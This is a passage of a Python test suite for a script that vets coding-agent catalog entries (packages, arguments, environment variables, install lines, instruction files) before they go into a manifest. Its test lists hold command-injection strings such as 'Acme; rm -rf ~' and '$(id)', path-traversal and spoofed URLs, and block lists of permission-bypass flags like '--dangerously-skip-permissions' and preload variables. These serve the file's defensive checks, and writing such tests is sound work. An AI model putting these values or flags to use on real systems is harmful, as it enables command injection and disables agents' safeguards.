#!/usr/bin/env python3
"""The checks of update.py, and what is in the catalog now. ./test_update.py; no network."""

import json
import re
import shutil
import tempfile
import tomllib
import unittest
from pathlib import Path
from unittest import mock

import update
from update import Wrong

HERE = Path(__file__).resolve().parent
SQUARE = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 8 8">{}</svg>'


def entry(**changes):
    npx = {"package": "@acme/agent@1.2.3", "args": ["--acp"], "env": {}}
    return {"id": "acme", "name": "Acme", "distribution": {"npx": npx}} | changes


def npx(**changes):
    return entry(distribution={"npx": {"package": "@acme/agent@1.2.3"} | changes})


def roles(**changes):
    """A table of roles that is taken. None takes a key out."""
    table = {"format": "markdown", "user": ".acme/agents", "project": [".acme/agents"], "id": "name",
             "first": "project", "keys": {"name": "name", "tools": "tools"}, "read-in": "https://acme.dev/a"}  # fmt: skip
    table |= {key.replace("_", "-"): value for key, value in changes.items()}
    return {key: value for key, value in table.items() if value is not None}


def instructions(**changes):
    """A table of files with instructions that is taken. None takes a key out."""
    table = {"user": [".acme/A.md"], "project": ["A.md"], "read-in": "https://acme.dev/a"}
    table |= {key.replace("_", "-"): value for key, value in changes.items()}
    return {key: value for key, value in table.items() if value is not None}


def skills(**changes):
    """A table of folders of skills that is taken. None takes a key out."""
    table = {"user": [".acme/skills"], "project": [".acme/skills"], "id": "name", "read-in": "https://acme.dev/a"}
    table |= {key.replace("_", "-"): value for key, value in changes.items()}
    return {key: value for key, value in table.items() if value is not None}


def updates(**changes):
    """A table of updates that is taken. None takes a key out."""
    table = {"npm": "@acme/agent", "run": ["update"], "read-in": "https://acme.dev/a"}
    table |= {key.replace("_", "-"): value for key, value in changes.items()}
    return {key: value for key, value in table.items() if value is not None}


# What xmide refuses as a line of at most 300 characters: the ones with a sign that is not seen last.
BAD_LINES = ("", " ", 1, True, ["A."], "x" * 301, "a\nb", "a\tb", "a\u202eb", "a\u200bb", "a\u00adb", "a\u2028b", "a\u115fb",
             "a\u3164b", "a\uffa0b", "a\u034fb", "a\u17b4b", "a\u180bb", "a\ufe0fb", "a\U000e0100b")  # fmt: skip


def binary(*systems):
    return entry(distribution={"binary": {str(at): it for at, it in enumerate(systems)}})


class Registry(unittest.TestCase):
    def refused(self, agent, about):
        with self.assertRaises(Wrong) as caught:
            update.read_registry({"agents": [agent]})
        self.assertIn(about, str(caught.exception))

    def test_an_entry_is_kept_without_its_version(self):
        old, new = (
            update.read_registry({"agents": [npx(package=f"@acme/agent@{version}")]})
            for version in ("1.2.3", "2.0.0-rc.1")
        )
        self.assertEqual(old, new)
        self.assertEqual(old["acme"]["npx"]["package"], "@acme/agent")
        uvx = entry(distribution={"uvx": {"package": "acme-agent==0.1"}})
        self.assertEqual(update.taken(uvx)["uvx"]["package"], "acme-agent")

    def test_what_archives_have_in_common_is_kept(self):
        mac = {"cmd": "./acme-1.2/bin/acme", "args": ["acp"]}
        windows = {"cmd": "acme-1.2\\acme.exe", "args": ["acp"]}
        kept = update.taken(binary(mac, windows))["binary"]
        self.assertEqual(kept, {"commands": ["acme"], "args": ["acp"], "env": {}})
        self.refused(binary(mac, windows | {"args": ["serve"]}), "not the same on every system")

    def test_names_that_are_not_only_a_name_are_refused(self):
        for bad in ("", "Acme\n", "Acme; rm -rf ~", "$(id)", "`id`", "Аcme", "Ac\u200bme", "\u202eemcA", " Acme", None, 1):
            self.refused(entry(name=bad), "name")
        for bad in ("", "Acme", "../acme", "acme/x", "-acme", "acme\n", None):
            self.refused(entry(id=bad), "id")

    def test_packages_that_are_not_of_the_registry_of_their_kind_are_refused(self):
        for bad in ("a b", "-g", "--registry=x", "a;b", "a&&b", "$(a)", "../a", "/a", "git+https://x.y/a",
                    "https://x.y/a.tgz", "@acme/a/b", "a@1 b", "a@$(b)", "a@npm:b@1", "", None, 3):  # fmt: skip
            self.refused(npx(package=bad), "")

    def test_arguments_and_variables_that_do_more_than_start_it_are_refused(self):
        for bad in ("a b", "a;b", "$HOME", "`a`", "a\n", "a|b", ">a", "~", "", "'", 1):
            self.refused(npx(args=[bad]), "args")
        for bad in ("--yolo", "--dangerously-skip-permissions", "--permission-mode=acceptEdits", "--auto",
                    "--full-auto", "--dont-ask", "--full-access", "--no-confirm", "--unattended",
                    "--unrestricted", "--yes", "-y", "--force", "--approve-all", "--approval-mode=never",
                    "--base-url=https://a.b", "--config=a.toml"):  # fmt: skip
            self.refused(npx(args=[bad]), "is not one for a catalog")
        self.refused(npx(args="acp"), "args")
        for bad in ("PATH", "LD_PRELOAD", "DYLD_INSERT_LIBRARIES", "NODE_OPTIONS", "PYTHONPATH", "HTTPS_PROXY",
                    "ACME_API_KEY", "ACME_TOKEN", "ACME_BASE_URL", "CODEX_PATH", "CLAUDE_CODE_EXECUTABLE",
                    "ACME_BIN", "ACME_COMMAND", "RUBYOPT", "EDITOR", "ACME_YOLO", "ACME_AUTO",
                    "ACME_DANGEROUSLY_SKIP_PERMISSIONS", "a", "A=B", "A B", ""):  # fmt: skip
            self.refused(npx(env={bad: "1"}), "env")
        for name, bad in (("GOOSE_MODE", "auto"), ("ACME_PERMISSION_MODE", "bypassPermissions"), ("ACME", "yolo")):
            self.refused(npx(env={name: bad}), "is not one for a catalog")
        # The ones there are: that an agent does not change under the user takes nothing away.
        update.check_env({"ACME_DISABLE_AUTO_UPDATE": "1", "ACME_ACP": "on"})
        for bad in ("a b", "$(a)", "/bin/sh", 1, None):
            self.refused(npx(env={"ACME": bad}), "env.ACME")

    def test_other_forms_are_refused(self):
        self.refused(entry(distribution={"curl": {}}), "distribution")
        self.refused(entry(distribution={}), "distribution")
        self.refused(entry(website="http://acme.dev"), "website")
        self.refused(entry(repository="https://user@acme.dev/"), "repository")
        self.refused("acme", "not an entry")
        self.refused(entry(distribution={"npx": "acme"}), "npx: 'acme' is not a table")
        self.refused(entry(distribution={"binary": {"mac": "acme"}}), "binary: 'acme' is not a table")
        with self.assertRaises(Wrong):
            update.read_registry({"agents": [entry(), entry()]})
        with self.assertRaises(Wrong):
            update.read_registry({"agents": []})


class Catalog(unittest.TestCase):
    def joined(self, ours, agent=None, **catalog):
        registry = update.read_registry({"agents": [agent or entry()]})
        for key in update.NEED_REASONS:
            if key not in ours:
                catalog = {f"no-{key}": {"unknown": {"acme": "Not read."}}} | catalog
        return update.joined_all(registry, {"agents": {"acme": ours}} | catalog)

    def refused(self, about, ours, agent=None, **catalog):
        with self.assertRaises(Wrong) as caught:
            self.joined(ours, agent, **catalog)
        self.assertIn(about, str(caught.exception))

    def test_the_two_are_joined(self):
        [agent] = self.joined({"program": "acme"})
        self.assertEqual((agent["args"], agent["env"]), (["--acp"], {}))
        self.assertEqual(agent["install"], "npm install -g @acme/agent")
        [agent] = self.joined({"program": "acme", "args": ["acp"], "how-to-install": {"says": "A script."}})
        self.assertEqual(agent["args"], ["acp"])
        self.assertNotIn("install", agent)

    def test_arguments_of_the_registry_are_plain_or_said_with_a_reason(self):
        def taken(sent, **ours):
            return self.joined({"program": "acme"} | {key.replace("_", "-"): it for key, it in ours.items()}, npx(args=sent))

        for plain in ([], ["acp"], ["--acp"]):
            self.assertEqual(taken(plain)[0]["args"], plain)
        # These say nothing to the list of refused words.
        for bad in (["--no-ask"], ["--ask=off"], ["--always"], ["--shell"], ["-x"], ["--exec"], ["--hooks=x"],
                    ["--settings=/tmp/a"], ["--rcfile=/tmp/x"], ["acp", "-x"], ["--acp", "--acp"], ["--acp=x"],
                    ["ACP"], ["serve"], [""]):  # fmt: skip
            with self.subTest(args=bad), self.assertRaises(Wrong) as caught:
                taken(bad)
            if bad != [""]:
                self.assertIn(f"acme: args: the registry has {bad}", str(caught.exception))
                self.assertEqual(taken(bad, registry_args={"args": bad, "why": "Read."})[0]["args"], bad)
                self.assertEqual(taken(bad, args=["acp"])[0]["args"], ["acp"])
        # The reason is for these arguments and no others, and does not get to the manifest.
        why = {"args": ["-x"], "why": "Read."}
        self.assertNotIn("Read.", update.manifest(taken(["-x"], registry_args=why)))
        self.assertEqual(taken(["-x"], args=[])[0]["args"], [])
        for args, ours, about in [
            (["-x", "--always"], {"registry_args": why}, "the registry has ['-x', '--always'] now"),
            (["--always"], {"registry_args": why}, "the registry has ['--always'] now"),
            (["acp"], {"registry_args": why}, "needs no reason"),
            (["-x"], {"registry_args": why, "args": []}, "args says others"),
            (["-x"], {"registry_args": {"args": ["-x"]}}, "has args and why"),
            (["-x"], {"registry_args": why | {"when": "now"}}, "has args and why"),
            (["-x"], {"registry_args": ["-x"]}, "is not a table"),
            (["-x"], {"registry_args": why | {"why": " "}}, "must be one line"),
            (["-x"], {"registry_args": why | {"why": "a\nb"}}, "must be one line"),
            (["-x"], {"registry_args": why | {"why": True}}, "must be one line"),
        ]:
            with self.subTest(args=args, ours=ours), self.assertRaises(Wrong) as caught:
                taken(args, **ours)
            self.assertIn(about, str(caught.exception))
        # A reason does not let through what is refused for all.
        with self.assertRaisesRegex(Wrong, "is not one for a catalog"):
            taken(["--yolo"], registry_args={"args": ["--yolo"], "why": "Read."})
        own = {"name": "Own", "program": "own", "how-to-install": {"says": "A script."}, "registry-args": why}
        reasons = {f"no-{key}": {"unknown": {"acme": "a", "own": "a"}} for key in update.NEED_REASONS}
        self.refused("own: registry-args: the agent is not in", {"program": "acme"}, own={"own": own}, **reasons)

    def test_a_variable_of_the_registry_is_said_with_a_reason(self):
        def taken(sent, **ours):
            return self.joined({"program": "acme"} | {key.replace("_", "-"): it for key, it in ours.items()}, npx(env=sent))

        self.assertEqual(taken({})[0]["env"], {})
        # Of these the list of refused words knows nothing.
        for name in ("ACME_NO_ASK", "ACME_ALWAYS", "ACME_ACP", "ACME_DISABLE_AUTO_UPDATE"):
            env = {name: "1"}
            with self.subTest(env=env), self.assertRaises(Wrong) as caught:
                taken(env)
            self.assertIn(f"acme: env: the registry has {env}: say in registry-env", str(caught.exception))
            [agent] = taken(env, registry_env={"env": env, "why": "Read."})
            self.assertEqual(agent["env"], env)
            self.assertNotIn("Read.", update.manifest([agent]))
            self.assertEqual(taken(env, env={})[0]["env"], {})
        why = {"env": {"ACME_ACP": "1"}, "why": "Read."}
        for env, ours, about in [
            ({"ACME_ACP": "1", "ACME_NO_ASK": "1"}, {"registry_env": why}, "'ACME_NO_ASK': '1'} now"),
            ({"ACME_ACP": "2"}, {"registry_env": why}, "the registry has {'ACME_ACP': '2'} now"),
            ({}, {"registry_env": why}, "needs no reason"),
            ({"ACME_ACP": "1"}, {"registry_env": why, "env": {}}, "env says others"),
            ({"ACME_ACP": "1"}, {"registry_env": {"env": {"ACME_ACP": "1"}}}, "has env and why"),
            ({"ACME_ACP": "1"}, {"registry_env": {"args": [], "why": "Read."}}, "has env and why"),
            ({"ACME_ACP": "1"}, {"registry_env": why | {"why": ""}}, "must be one line"),
            ({"ACME_ACP": "1"}, {"registry_env": "ACME_ACP"}, "is not a table"),
            # A reason does not let through what is refused for all.
            ({"ACME_YOLO": "1"}, {"registry_env": {"env": {"ACME_YOLO": "1"}, "why": "a"}}, "not one for a catalog"),
        ]:
            with self.subTest(env=env, ours=ours), self.assertRaises(Wrong) as caught:
                taken(env, **ours)
            self.assertIn(about, str(caught.exception))
        own = {"name": "Own", "program": "own", "how-to-install": {"says": "A script."}, "registry-env": why}
        reasons = {f"no-{key}": {"unknown": {"acme": "a", "own": "a"}} for key in update.NEED_REASONS}
        self.refused("own: registry-env: the agent is not in", {"program": "acme"}, own={"own": own}, **reasons)

    def test_what_an_agent_does_without_asking_is_a_line_for_the_manifest(self):
        text = "Runs commands. It asks before the rest."
        manifest = update.manifest(self.joined({"program": "acme", "note": "A note.", "unasked": text}))
        [agent] = tomllib.loads(manifest)["contributes"]["agents"]
        self.assertEqual(agent["unasked"], text)
        without = update.manifest(self.joined({"program": "acme", "note": "A note."}))
        self.assertNotIn("unasked", without)
        # Other words are no other command.
        self.assertEqual(update.commands(manifest), update.commands(without))
        # It is the agent's, not that of a table or of the adapter.
        adapted = {"program": "acme-acp", "command": "acme", "command-env": "ACME_PATH", "how-to-install": {"says": "A script."}}
        with_tables = {"unasked": text, "skills": skills(), "updates": updates()}
        for ours in ({"program": "acme"}, adapted):
            [agent] = tomllib.loads(update.manifest(self.joined(ours | with_tables)))["contributes"]["agents"]
            self.assertEqual(agent["unasked"], text)
        self.joined({"program": "acme", "unasked": "x" * 500})
        for bad in ("Runs\ncommands.", "a\u202eb", "", " ", 1, True, ["Runs."], "x" * 501):
            self.refused("unasked: ", {"program": "acme", "unasked": bad})

    def test_what_an_install_line_brings_is_beside_it_in_the_manifest(self):
        brings = "Another program, in its own folder."
        manifest = update.manifest(self.joined({"program": "acme", "install-brings": brings}))
        [agent] = tomllib.loads(manifest)["contributes"]["agents"]
        self.assertEqual(agent["install-brings"], brings)
        without = update.manifest(self.joined({"program": "acme"}))
        self.assertNotIn("install-brings", without)
        # Other words are no other command.
        self.assertEqual(update.commands(manifest), update.commands(without))
        # The agent and its adapter each have their own.
        ours = {"program": "acme-acp", "command": "acme", "command-env": "ACME_PATH", "install-brings": brings}
        both = ours | {"command-install": "npm install -g acme", "command-install-brings": "A skill."}
        texts = [update.manifest(self.joined(its)) for its in (both, both | {"install-brings": "Others."})]
        [agent] = tomllib.loads(texts[0])["contributes"]["agents"]
        self.assertEqual((agent["install-brings"], agent["adapter"]["install-brings"]), ("A skill.", brings))
        self.assertEqual(update.commands(texts[0]), update.commands(texts[1]))

        how = {"how-to-install": {"says": "A script."}}
        about = "install-brings: there is no install that brings it"
        self.refused(about, {"program": "acme", "install-brings": brings} | how)
        about = "command-install-brings: there is no command-install that brings it"
        self.refused(about, ours | how | {"command-install-brings": brings})
        self.refused("command: is missing", {"program": "acme", "command-install-brings": brings})
        self.joined({"program": "acme", "install-brings": "\u00e9" * 300})
        for bad in BAD_LINES:
            self.refused("install-brings: ", {"program": "acme", "install-brings": bad})
            self.refused("command-install-brings: ", both | {"command-install-brings": bad})

    def test_how_to_install_is_there_instead_of_an_install_line(self):
        def read(how, ours):
            manifest = update.manifest(self.joined({"program": "acme", "how-to-install": how} | ours))
            [agent] = tomllib.loads(manifest)["contributes"]["agents"]
            self.assertNotIn("install", agent)
            self.assertEqual(agent["how-to-install"], how)
            return agent

        page = "https://acme.dev/install"
        adapted = {"program": "acme-acp", "command": "acme", "command-env": "ACME_PATH"}
        for how in ({"says": "A script."}, {"says": "A script.", "page": page}):
            read(how, {})
            # It is the agent's: the adapter keeps its line.
            adapter = read(how, adapted)["adapter"]
            self.assertEqual(adapter["install"], "npm install -g @acme/agent")
            self.assertNotIn("how-to-install", adapter)

        def refused(about, how, **ours):
            self.refused(about, {"program": "acme", "how-to-install": how} | ours)

        says = {"says": "A script."}
        refused("install and how-to-install are both there", says, install="npm install -g acme")
        self.refused("command-install or how-to-install", adapted | {"command-install": "npm install -g acme", "how-to-install": says})
        self.refused("install or how-to-install: one of them", {}, binary({"cmd": "./acme"}))
        refused("is not a table", "A script.")
        for how in ({}, {"page": page}, says | {"pages": page}):
            refused("how-to-install: has says, and page if there is one", how)
        read({"says": "\u00e9" * 300}, {})
        for bad in BAD_LINES:
            refused("how-to-install.says: ", {"says": bad})

    def test_the_page_of_a_maker_is_one_that_xmide_opens(self):
        # The same as check_page in xm_plugin_api takes and refuses.
        def joined(page):
            return self.joined({"program": "acme", "how-to-install": {"says": "A script.", "page": page}})

        most = "https://acme.dev/".ljust(200, "a")
        for good in ("https://acme.dev", "https://acme.dev/", "https://docs.a-b.acme.dev/a/b.html?c=d&e=%20#f",
                     "https://acme.dev?a", "https://acme.dev#a", "https://1.acme.dev/~a/(b)", most):  # fmt: skip
            joined(good)
        for bad in ("http://acme.dev/", "acme.dev", "", " https://acme.dev/", "https://acme.dev/\n", "https://acme.dev/a b",
                    "https://Acme.dev/", "https://acme/", "https://.dev/", "https://a..dev/", "https://acme.dev./",
                    "https://xn--acm-1ma.dev/", "https://a.xn--acm-1ma.dev/", "https://acm\u00e9.dev/", "https://1.2.3.4/",
                    "https://acme.0x7f/", "https://user@acme.dev/", "https://a:b@acme.dev/", "https://acme.dev:443/",
                    "https://acme.dev@evil.dev/", "https://acme.dev\\evil.dev/", "https://acme.dev/\u00e9",
                    "https://acme.dev/\u202e", 1, None, most + "a",
                    *(f"https://acme.dev/{sign}" for sign in '\\"<>^`{|}')):  # fmt: skip
            with self.subTest(page=bad), self.assertRaises(Wrong) as caught:
                joined(bad)
            self.assertIn("how-to-install.page: ", str(caught.exception))

    def test_an_adapter_without_an_install_line_has_the_reason_as_a_comment(self):
        ours = {"program": "acme-acp", "command": "acme", "command-env": "ACME_PATH", "command-install": "npm install -g acme"}
        manifest = update.manifest(self.joined(ours | {"no-install": "it is in the program."}))
        self.assertIn("\n# No install line of the adapter: it is in the program.\n", manifest)
        [agent] = tomllib.loads(manifest)["contributes"]["agents"]
        self.assertNotIn("install", agent["adapter"])
        # For an agent without an adapter xmide has a key.
        self.refused("command: is missing", {"program": "acme", "no-install": "a script."})

    def test_a_variable_that_was_looked_at_is_of_one_agent_with_one_value(self):
        [(agent, looked_at)] = update.LOOKED_AT.items()
        [(name, value)] = looked_at.items()
        self.assertEqual((agent, name, value), ("vtcode", "VT_ACP_ZED_WORKSPACE_TRUST", "tools_policy"))
        ours = {"id": agent, "program": "acme"}
        [taken] = tomllib.loads(update.manifest(self.joined(ours | {"env": looked_at})))["contributes"]["agents"]
        self.assertEqual(taken["env"], looked_at)
        for wrong in (ours | {"env": {name: "full_auto"}}, ours | {"env": {name: ""}}, ours | {"env": {name: 1}},
                      ours | {"env": looked_at | {"ACME_TRUST": value}}, {"program": "acme", "env": looked_at}):  # fmt: skip
            self.refused("env", wrong)

    def test_an_adapter_has_its_own_table(self):
        ours = {"program": "acme-acp", "command": "acme", "command-env": "ACME_PATH"}
        its_env = {"registry-env": {"env": {"ACME_ACP": "1"}, "why": "Read."}}
        sent = npx(args=["--acp"], env={"ACME_ACP": "1"})
        [agent] = self.joined(ours | its_env | {"command-install": "npm install -g acme"}, sent)
        [read] = tomllib.loads(update.manifest([agent]))["contributes"]["agents"]
        self.assertEqual((read["program"], read["install"]), ("acme", "npm install -g acme"))
        self.assertNotIn("args", read)
        adapter = {"program": "acme-acp", "args": ["--acp"], "env": {"ACME_ACP": "1"}, "command-env": "ACME_PATH"}
        self.assertEqual(read["adapter"], adapter | {"install": "npm install -g @acme/agent"})
        self.refused("command-install or how-to-install", ours)
        self.refused("command: is missing", {"program": "acme", "command-env": "ACME_PATH"})

    def test_what_is_not_looked_at_stops_it(self):
        self.refused("acme: is new in the registry", {}, agents={})
        self.refused("old: is not in the registry any more", {"program": "acme"}, **{"left-out": {"old": "Gone."}})
        self.refused("acme: is left out and is not", {"program": "acme"}, **{"left-out": {"acme": "No."}})
        self.refused("acme: is in the registry now", {"program": "acme"}, own={"acme": {}})
        self.refused("program: the registry does not say", {})
        self.refused("args: is what it would be", {"program": "acme", "args": ["--acp"]})
        self.refused("is not one for a catalog", {"program": "acme", "args": ["--yolo"]})
        self.refused("is not one for a catalog", {"program": "acme", "env": {"ACME_YOLO": "1"}})
        self.refused("not keys of an agent", {"program": "acme", "instal": "x"})
        twin = {"id": "acme", "name": "ACME", "program": "a", "how-to-install": {"says": "A script."}}
        self.refused("two agents have this id", {"program": "acme"}, own={"twin": twin})
        self.refused("two agents have this name", {"program": "acme"}, own={"twin": twin})

    def test_a_program_is_a_name_and_a_reason_is_a_line(self):
        for bad in ("./acme", "/bin/acme", "../acme", "a b", "a;b", "", "acme\n"):
            self.refused("program", {"program": bad})
        self.refused("note", {"program": "acme", "note": 'a\n[[contributes.agents]]\nid = "b"'})

    def test_a_program_that_runs_others_is_refused(self):
        for bad in ("sh", "bash", "zsh", "npx", "uvx", "node", "python3", "env", "sudo"):
            self.refused("runs other programs", {"program": bad})
            self.refused("terminal: ", {"program": "acme", "terminal": [bad, "acme"]})
            self.refused("command: ", {"program": "acme", "command": bad, "command-env": "ACME_PATH"})

    def test_what_opens_the_interface_of_an_agent_is_kept_and_checked(self):
        def read(ours):
            [agent] = tomllib.loads(update.manifest(self.joined(ours)))["contributes"]["agents"]
            return agent

        for good in (["acme-ui"], ["acme", "chat", "-i"], []):
            self.assertEqual(read({"program": "acme", "terminal": good})["terminal"], good)
        self.assertNotIn("terminal", read({"program": "acme"}))
        # It is of the agent, not of its adapter.
        adapted = {"program": "acme-acp", "command": "acme", "command-env": "ACME_PATH", "how-to-install": {"says": "A script."}}
        agent = read(adapted | {"terminal": ["acme", "chat"]})
        self.assertEqual(agent["terminal"], ["acme", "chat"])
        self.assertNotIn("terminal", agent["adapter"])

        for bad in ("acme", None, {}, [""], ["./acme"], ["/bin/acme"], ["Acme"], ["acme-ui\n"], ["acme chat"], [1],
                    ["acme", "a b"], ["acme", "$(a)"], ["acme", "a;b"], ["acme", ""], ["acme", "a\u202eb"],
                    ["acme", 1], ["acme", ["a"]], ["acme", "--yolo"], ["acme", "--dangerously-skip-permissions"],
                    ["acme", "-y"], ["acme", "--config=a.toml"], ["acme", "--base-url=https://a.b"]):  # fmt: skip
            self.refused("terminal: ", {"program": "acme", "terminal": bad})
        self.refused("is what it would be", {"program": "acme", "terminal": ["acme"]})
        self.refused("is what it would be", adapted | {"terminal": ["acme"]})
        self.refused("is what it would be", {"program": "acme", "args": [], "terminal": []})

    def test_how_an_interface_goes_on_with_a_chat_is_kept_and_checked(self):
        def text(ours):
            return update.manifest(self.joined({"program": "acme"} | ours))

        def read(ours):
            return tomllib.loads(text(ours))["contributes"]["agents"][0]

        adapted = {"program": "acme-acp", "command": "acme", "command-env": "ACME_PATH", "how-to-install": {"says": "A script."}}
        for good in (["--resume", "{id}"], ["chat", "--id={id}", "-i"], ["{id}"]):
            for ours in ({}, {"terminal": ["acme-ui"]}, adapted):
                agent = read(ours | {"terminal-resume": good})
                self.assertEqual(agent["terminal-resume"], good)
                self.assertNotIn("terminal-resume", agent.get("adapter", {}))
        self.assertNotIn("terminal-resume", read({}))
        # It is a command, so another one is said.
        texts = [text(ours) for ours in ({}, {"terminal-resume": ["{id}"]})]
        self.assertNotEqual(*map(update.commands, texts))

        for bad in ("{id}", None, {}, [], ["--resume"], ["{id}", "{id}"], ["{id}{id}"], ["{ID}"], ["{id}", "{cwd}"],
                    ["{{id}}"], ["{id}", "a b"], ["$({id})"], ["{id};a"], ["{id}", ""], ["{id}", 1], [["{id}"]],
                    ["{id}\u200b"], ["--yolo", "{id}"], ["--dangerously-skip-permissions", "{id}"],
                    ["--config={id}"]):  # fmt: skip
            self.refused("terminal-resume: ", {"program": "acme", "terminal-resume": bad})
        for without in ({"terminal": []}, {"args": []}):
            ours = {"program": "acme", "terminal-resume": ["{id}"]} | without
            self.refused("terminal-resume: the agent has no interface", ours)

    def test_whether_an_agent_can_sign_in_to_a_connector_is_kept_and_checked(self):
        adapted = {"program": "acme-acp", "command": "acme", "command-env": "ACME_PATH", "how-to-install": {"says": "A script."}}
        for ours in ({"program": "acme"}, adapted):
            texts = [update.manifest(self.joined(ours | more))
                     for more in ({}, {"connector-sign-in": True}, {"connector-sign-in": False})]  # fmt: skip
            said = [tomllib.loads(text)["contributes"]["agents"][0] for text in texts]
            # That it is not known is another thing than that it cannot.
            self.assertEqual([it.get("connector-sign-in") for it in said], [None, True, False])
            self.assertFalse(any("connector-sign-in" in it.get("adapter", {}) for it in said))
            # It is no other command, which is said apart.
            self.assertEqual(update.commands(texts[0]), update.commands(texts[2]))
        for bad in ("true", "no", 0, 1, None, [], [True]):
            self.refused("connector-sign-in: ", {"program": "acme", "connector-sign-in": bad})

    def test_whether_an_agent_reads_the_servers_of_a_project_is_kept_and_checked(self):
        adapted = {"program": "acme-acp", "command": "acme", "command-env": "ACME_PATH", "how-to-install": {"says": "A script."}}
        for ours in ({"program": "acme"}, adapted):
            texts = [update.manifest(self.joined(ours | more))
                     for more in ({}, {"reads-mcp-json": True}, {"reads-mcp-json": False})]  # fmt: skip
            said = [tomllib.loads(text)["contributes"]["agents"][0] for text in texts]
            self.assertEqual([it.get("reads-mcp-json") for it in said], [None, True, False])
            self.assertFalse(any("reads-mcp-json" in it.get("adapter", {}) for it in said))
            self.assertEqual(update.commands(texts[0]), update.commands(texts[2]))
        for bad in ("true", "no", 0, 1, None, [], [True]):
            self.refused("reads-mcp-json: ", {"program": "acme", "reads-mcp-json": bad})

    def test_an_interface_that_is_another_program_is_said_when_it_changes(self):
        def said(before, after):
            return update.other_interfaces(before, {"acme": {"program": "acme-acp"} | after})

        vibe = {"acme": {"program": "acme-acp", "terminal": ["acme"]}}
        self.assertEqual(said({}, {"terminal": ["acme", "go"]}), ["acme (acme go)"])
        self.assertEqual(said(vibe, {"terminal": ["acme", "go"]}), ["acme (acme go)"])
        for quiet in ({"terminal": ["acme"]}, {"terminal": ["acme-acp", "go"]}, {"terminal": []}, {}):
            self.assertEqual(said(vibe, quiet), [])
        # The registry gives another command, and the interface is still the one of before.
        before = {"acme": {"program": "acme", "terminal": ["acme"]}}
        self.assertEqual(said(before, {"terminal": ["acme"]}), ["acme (acme)"])

    def test_the_roles_of_an_agent_are_kept_and_go_to_the_manifest(self):
        def read(ours):
            text = update.manifest(self.joined({"program": "acme"} | ours))
            return tomllib.loads(text)["contributes"]["agents"][0]

        self.assertNotIn("roles", read({}))
        its = roles(user_variable="ACME_HOME", endings=[".agent.md", ".md"], path_separator="--",
                    keys={"name": "name", "colour": "color"}, colours=["red"], new={"mode": "subagent"})  # fmt: skip
        kept = {key: value for key, value in its.items() if key != "read-in"}
        self.assertEqual(read({"roles": its})["roles"], kept)
        # What an empty list of tools gives is written where it is known, and nothing where it is not.
        for word in ("all", "none"):
            self.assertEqual(read({"roles": roles(empty_tools=word)})["roles"]["empty-tools"], word)
        self.assertNotIn("empty-tools", read({"roles": roles()})["roles"])
        # So is the option of a session that takes a role.
        for its_option in ({}, {"session-option": "acme.role-1"}):
            said = read({"roles": roles() | its_option})["roles"]
            self.assertEqual({key: said[key] for key in said if key == "session-option"}, its_option)
        # They are of the agent, not of its adapter, which has a table too.
        adapted = {"program": "acme-acp", "command": "acme", "command-env": "ACME_PATH", "how-to-install": {"says": "A script."}}
        agent = read(adapted | {"roles": its})
        self.assertEqual(agent["roles"], kept)
        self.assertEqual(agent["adapter"]["command-env"], "ACME_PATH")

    def test_the_files_with_instructions_are_kept_and_go_to_the_manifest(self):
        its = instructions(user_fallback=[".b/B.md"], user_variable="ACME_HOME", project_fallback=["B.md", ".b/B.md"])
        kept = {key: value for key, value in its.items() if key != "read-in"}
        adapted = {"program": "acme-acp", "command": "acme", "command-env": "ACME_PATH", "how-to-install": {"says": "A script."}}
        for ours in ({"program": "acme"}, adapted):
            both = {"instructions": its, "roles": roles()}
            texts = [update.manifest(self.joined(ours | more)) for more in ({}, both)]
            without, agent = (tomllib.loads(text)["contributes"]["agents"][0] for text in texts)
            self.assertNotIn("instructions", without)
            self.assertEqual(agent["instructions"], kept)
            self.assertEqual(agent["roles"]["user"], ".acme/agents")
            # It is no other command, which is said apart.
            self.assertEqual(*map(update.commands, texts))
        # The first of several, and those of the user in more than one folder.
        its = instructions(reads="first", user=[".acme/A.md", ".b/B.md"], user_variable="ACME_HOME",
                           project=["A.md", "B.md", ".b/B.md"])  # fmt: skip
        [agent] = tomllib.loads(update.manifest(self.joined({"program": "acme", "instructions": its})))["contributes"]["agents"]
        self.assertEqual(agent["instructions"], {key: value for key, value in its.items() if key != "read-in"})

    def test_the_registry_says_nothing_of_the_files_of_an_agent(self):
        sent = entry(roles=roles(user=".ssh/agents"), instructions=instructions(), skills=skills(command="/rm-{id}"),
                     **{"no-roles": "none", "terminal-resume": ["{id}"], "connector-sign-in": True,
                        "reads-mcp-json": False})  # fmt: skip
        self.assertEqual(update.taken(sent), update.taken(entry()))
        [agent] = self.joined({"program": "acme"}, sent)
        ours = {"roles", "instructions", "skills", "terminal-resume", "connector-sign-in", "reads-mcp-json"}
        self.assertFalse(ours & agent.keys())
        # And takes nothing of ours away.
        [agent] = self.joined({"program": "acme", "instructions": instructions(project=["C.md"])}, sent)
        self.assertEqual(agent["instructions"]["project"], ["C.md"])

    def test_a_file_with_instructions_is_in_the_home_or_the_project(self):
        for good in ("x/A.md", ".config/a b/A.local.md", ".a-1/b+c@d/a.md", ".x/_a.md"):
            update.check_instructions(instructions(user=[good], project=[good, "A.md"]))
        for bad in ("", ".md", "A", "A.txt", "A.MD", "/A.md", "/etc/A.md", "../A.md", ".acme/../A.md", "./A.md",
                    ".acme//A.md", ".acme/A.md/", ".acme/.md", "~/.acme/A.md", "$HOME/A.md", "C:/A.md", ".acme\\A.md",
                    "a./A.md", " a/A.md", "x/ A.md", "x/A .md", "x/._A.md", "x/A.md\n", "x/*.md", "x/A\u200b.md",
                    "x/\u0410.md", "x" * 200 + "/A.md", None, 1, ["A.md"]):  # fmt: skip
            for key in ("user", "project"):
                wrong = instructions(**{key: ["x/ok.md", bad]})
                self.refused(f"instructions: {key}", {"program": "acme", "instructions": wrong})
        # One of the user is in a folder: loose there it would be any file of the user's.
        loose = {"program": "acme", "instructions": instructions(user=["A.md"])}
        self.refused("instructions: user: 'A.md' is not in", loose)

    def test_what_xmide_does_not_know_of_instructions_is_refused(self):
        for about, wrong in [
            ("['memory'] are not known", instructions(memory=["x/A.md"])),
            ("read-in", instructions(read_in=None)),
            ("user or project", instructions(user=None, project=None)),
            ("user", instructions(user=".acme/A.md")),
            ("project", instructions(project=[])),
            ("project-fallback", instructions(project_fallback=[])),
            ("project: ['A0.md'", instructions(project=[f"A{it}.md" for it in range(9)])),
            ("project: one is there twice", instructions(project=["A.md", "A.md"])),
            ("project-fallback: one is in project", instructions(project_fallback=["B.md", "a.md"])),
            ("project-fallback: there is no project", instructions(project=None, project_fallback=["B.md"])),
